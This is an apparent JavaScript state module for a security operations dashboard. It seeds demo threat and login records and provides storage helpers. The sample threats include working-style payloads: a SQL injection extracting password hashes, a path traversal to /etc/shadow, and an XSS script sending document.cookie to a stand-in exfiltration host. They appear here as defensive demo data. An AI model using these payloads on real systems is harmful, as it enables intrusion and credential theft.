const STORAGE_KEY = 'aegissoc_state_v1';

function minutesAgo(mins) {
  return new Date(Date.now() - mins * 60000).toISOString();
}

function buildBaselineState() {
  const settings = {
    bruteForceThreshold: 5,
    autoMitigateScore: 85,
    autoMitigate: true
  };

  const threats = [
    {
      id: 'thr-1001',
      timestamp: minutesAgo(6),
      severity: 'Critical',
      classification: 'SQL Injection',
      sourceIp: '185.220.101.42',
      endpoint: '/api/v1/users/search',
      payload: "q=admin' UNION SELECT username, password_hash FROM accounts--",
      userAgent: 'sqlmap/1.7.11',
      riskScore: 96,
      confidence: 98,
      status: 'Open',
      signals: ['SQLi Union Select Signature', 'Automated Scanner User-Agent', 'Tor Exit Node Range'],
      recommendation: 'Block source IP at WAF edge, enforce parameterized queries on /api/v1/users/search, and rotate exposed session tokens.'
    },
    {
      id: 'thr-1002',
      timestamp: minutesAgo(19),
      severity: 'High',
      classification: 'Credential Stuffing',
      sourceIp: '91.132.147.88',
      endpoint: '/api/v1/auth/login',
      payload: '{"email":"finance-ops@corp.local","password":"[REDACTED]"}',
      userAgent: 'python-requests/2.31.0',
      riskScore: 84,
      confidence: 91,
      status: 'Investigating',
      signals: ['High-Velocity Auth Burst (14 req/5m)', 'Headless HTTP Client UA'],
      recommendation: 'Enforce adaptive rate-limiting and challenge 91.132.147.88 with MFA step-up.'
    },
    {
      id: 'thr-1003',
      timestamp: minutesAgo(42),
      severity: 'High',
      classification: 'Path Traversal',
      sourceIp: '45.155.205.19',
      endpoint: '/assets/download',
      payload: 'file=../../../../etc/shadow',
      userAgent: 'curl/8.4.0',
      riskScore: 88,
      confidence: 95,
      status: 'Mitigated',
      signals: ['Directory Traversal Pattern (../)', 'Sensitive System File Target'],
      recommendation: 'Auto-mitigated via edge rule. Validate canonical file paths against allowlist directory.'
    },
    {
      id: 'thr-1004',
      timestamp: minutesAgo(75),
      severity: 'Medium',
      classification: 'Reflected XSS Probe',
      sourceIp: '103.145.12.77',
      endpoint: '/portal/support',
      payload: 'subject=<script>fetch("https://exfil.invalid/?c="+document.cookie)</script>',
      userAgent: 'Mozilla/5.0 (X11; Linux x86_64) Chrome/121.0',
      riskScore: 68,
      confidence: 87,
      status: 'Open',
      signals: ['Inline Script Tag Injection', 'Document Cookie Access Attempt'],
      recommendation: 'Sanitize HTML output in support subject field and verify Content-Security-Policy header.'
    },
    {
      id: 'thr-1005',
      timestamp: minutesAgo(130),
      severity: 'Low',
      classification: 'Reconnaissance Scan',
      sourceIp: '172.104.241.15',
      endpoint: '/.env',
      payload: 'GET /.env HTTP/1.1',
      userAgent: 'Nuclei - Open-source project',
      riskScore: 44,
      confidence: 93,
      status: 'Mitigated',
      signals: ['Sensitive Config Probe (/.env)', 'Known Vulnerability Scanner UA'],
      recommendation: 'Confirmed 404/403 response. Keep automated scanner IP on watchlist.'
    }
  ];

  const logins = [
    {
      id: 'log-2001',
      timestamp: minutesAgo(9),
      user: 'arjun.mehta@corp.local',
      ip: '198.51.100.24',
      location: 'Frankfurt, DE (prev: Bengaluru, IN)',
      device: 'Linux / Firefox 122',
      signals: ['Impossible Travel (6,980 km in 18m)', 'Unrecognized Device'],
      riskScore: 91,
      decision: 'Blocked'
    },
    {
      id: 'log-2002',
      timestamp: minutesAgo(28),
      user: 'priya.nair@corp.local',
      ip: '49.36.142.109',
      location: 'Mumbai, IN',
      device: 'macOS / Chrome 124',
      signals: ['Off-Hours Access (03:14 UTC)', 'New Subnet'],
      riskScore: 58,
      decision: 'MFA Challenge'
    },
    {
      id: 'log-2003',
      timestamp: minutesAgo(51),
      user: 'sec-admin@corp.local',
      ip: '185.220.101.42',
      location: 'Amsterdam, NL',
      device: 'Python-Requests / Automated',
      signals: ['Brute-Force Burst (11 failed)', 'Tor Exit Node'],
      riskScore: 95,
      decision: 'Blocked'
    },
    {
      id: 'log-2004',
      timestamp: minutesAgo(95),
      user: 'daniel.kim@corp.local',
      ip: '172.58.92.14',
      location: 'Seattle, US',
      device: 'Windows 11 / Edge 124',
      signals: ['Baseline Verified'],
      riskScore: 12,
      decision: 'Allowed'
    }
  ];

  const hourly = Array.from({ length: 24 }, (_, idx) => ({
    hour: idx,
    threats: Math.max(1, Math.round(3 + Math.sin(idx / 3) * 3 + (idx > 18 ? 4 : 0))),
    anomalies: Math.max(0, Math.round(1 + Math.cos(idx / 4) * 2 + (idx > 19 ? 2 : 0)))
  }));

  const reports = [];

  return {
    settings,
    threats,
    logins,
    hourly,
    reports
  };
}

export function loadState() {
  try {
    const raw = localStorage.getItem(STORAGE_KEY);
    if (!raw) {
      const seed = buildBaselineState();
      saveState(seed);
      return seed;
    }
    const parsed = JSON.parse(raw);
    if (!parsed || !Array.isArray(parsed.threats) || !Array.isArray(parsed.logins)) {
      const seed = buildBaselineState();
      saveState(seed);
      return seed;
    }
    return parsed;
  } catch {
    const seed = buildBaselineState();
    saveState(seed);
    return seed;
  }
}

export function saveState(state) {
  localStorage.setItem(STORAGE_KEY, JSON.stringify(state));
}

export function resetState() {
  const seed = buildBaselineState();
  saveState(seed);
  return seed;
}

export function clearLogs(state) {
  const next = {
    ...state,
    threats: [],
    logins: [],
    hourly: state.hourly.map((h) => ({ ...h, threats: 0, anomalies: 0 }))
  };
  saveState(next);
  return next;
}

export function getStorageSizeKB() {
  const raw = localStorage.getItem(STORAGE_KEY) || '';
  return (new Blob([raw]).size / 1024).toFixed(1);
}

export function addThreat(state, threat) {
  const threats = [threat, ...state.threats].slice(0, 120);
  const currentHour = new Date(threat.timestamp).getHours();
  const hourly = state.hourly.map((bucket) =>
    bucket.hour === currentHour ? { ...bucket, threats: bucket.threats + 1 } : bucket
  );
  const next = { ...state, threats, hourly };
  saveState(next);
  return next;
}

export function updateThreatStatus(state, id, status) {
  const threats = state.threats.map((item) =>
    item.id === id ? { ...item, status } : item
  );
  const next = { ...state, threats };
  saveState(next);
  return next;
}

export function addLoginSession(state, session) {
  const logins = [session, ...state.logins].slice(0, 120);
  const currentHour = new Date(session.timestamp).getHours();
  const isAnomaly = session.riskScore >= 50;
  const hourly = state.hourly.map((bucket) =>
    bucket.hour === currentHour && isAnomaly
      ? { ...bucket, anomalies: bucket.anomalies + 1 }
      : bucket
  );
  const next = { ...state, logins, hourly };
  saveState(next);
  return next;
}

export function addReport(state, report) {
  const reports = [report, ...state.reports].slice(0, 25);
  const next = { ...state, reports };
  saveState(next);
  return next;
}

export function saveSettings(state, settings) {
  const next = { ...state, settings };
  saveState(next);
  return next;
}
